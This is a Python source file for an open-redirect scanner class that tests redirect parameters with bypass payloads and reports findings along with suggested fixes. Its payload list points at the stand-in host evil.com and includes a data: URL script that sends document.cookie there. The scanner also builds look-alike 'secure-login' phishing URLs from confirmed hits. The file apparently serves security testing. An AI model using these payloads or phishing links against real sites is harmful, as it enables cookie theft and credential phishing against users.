import requests
import uuid
import logging
from typing import List, Dict, Any
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

logger = logging.getLogger(__name__)

class RedirectChainService:
    """
    Advanced Open Redirect scanner with phishing chain generation.
    Goes beyond simple redirect detection by demonstrating the real-world 
    phishing impact of the vulnerability.
    """

    REDIRECT_PARAMS = [
        "redirect", "url", "next", "return", "goto", "returnto", 
        "destination", "redir", "target", "ref", "referer", 
        "forward", "continue", "redirect_uri", "callback", 
        "success_url", "cancel_url", "u", "path"
    ]

    # Bypass techniques and payloads
    PAYLOADS = [
        "https://evil.com",
        "//evil.com",
        "/\\evil.com",
        "https:evil.com",
        "///evil.com",
        "\/\/evil.com",
        ".evil.com",
        "evil.com%2F@target.com",    # Auth Confusion
        "https://target.com@evil.com",# @ trick
        "javascript:alert(document.domain)",
        "data:text/html,<script>document.location='https://evil.com?c='+document.cookie</script>"
    ]

    def scan(self, target_url: str, scan_id: str, discovered_urls: List[str], progress_callback=None) -> List[Dict[str, Any]]:
        findings = []
        domain = urlparse(target_url).netloc
        
        # Deduplicate and prioritize URLs with parameters
        urls_to_test = [u for u in list(set(discovered_urls)) if "?" in u][:50]
        if not urls_to_test:
            urls_to_test = [target_url]

        for i, url in enumerate(urls_to_test):
            if progress_callback:
                progress_callback(f"🔎 Probing redirection logic: {urlparse(url).path or '/'}", 
                                  10 + int((i/len(urls_to_test)) * 80))
            
            findings.extend(self._test_url(url, scan_id, domain))
            
            # Optimization: don't flood the same endpoint once one vuln is found
            if len(findings) > 5: break
            
        return findings

    def _test_url(self, url: str, scan_id: str, domain: str) -> List[Dict[str, Any]]:
        findings = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for param, values in params.items():
            if param.lower() not in self.REDIRECT_PARAMS:
                continue

            for payload in self.PAYLOADS:
                test_params = dict(params)
                test_params[param] = [payload]
                test_url = urlunparse(parsed._replace(
                    query=urlencode(test_params, doseq=True)
                ))

                try:
                    # We use allow_redirects=False to catch the 3xx response manually
                    r = requests.get(test_url, timeout=10, allow_redirects=False, verify=False)
                    location = r.headers.get("location", "")

                    # Check if the location header matches our payload (or bypass variants)
                    if r.status_code in [301, 302, 303, 307, 308]:
                        if "evil.com" in location or \
                           location.startswith("//") or \
                           "@evil" in location or \
                           "javascript:" in location or \
                           "data:" in location:

                            # Generate the Proof-of-Concept phishing URL
                            # We replace 'evil.com' with a trustworthy-looking subdomain variant of the target
                            phishing_url = test_url.replace("evil.com", f"secure-login-{domain}")

                            findings.append({
                                "scan_id": uuid.UUID(scan_id),
                                "vuln_type": "Open Redirect Chain",
                                "severity": "high",
                                "category": "Logic & Redirection",
                                "url": test_url,
                                "parameter": param,
                                "evidence": f"Redirect confirmed to external target: {location}\nGenerated Phishing POC: {phishing_url}",
                                "description": f"The '{param}' parameter is vulnerable to Open Redirection. An attacker can craft a URL that looks like it belongs to your domain but sends victims to a malicious site.",
                                "layman_explanation": f"An attacker can send this link: {phishing_url}\nBecause it starts with your domain, users will trust it. Upon clicking, they are immediately sent to a malicious site that might look like your login page to steal their password.",
                                "attack_payload": payload,
                                "attack_worked": True,
                                "was_attempted": True,
                                "tool_source": "redirect_chain_engine",
                                "owasp_category": "A01:2021 - Broken Access Control",
                                "money_loss_min": 15000,
                                "money_loss_max": 2500000,
                                "attack_name": "Phishing-Chained Open Redirect",
                                "quick_fix": "Use a whitelist of allowed redirection targets (e.g., only same-origin URLs or specific domains) or use an indirect redirect where a key maps to a hardcoded URL on the backend.",
                            })
                            # One payload success per parameter is enough
                            break
                            
                except Exception as e:
                    logger.debug(f"Redirect probe failed for {test_url}: {e}")
                    continue
                    
        return findings
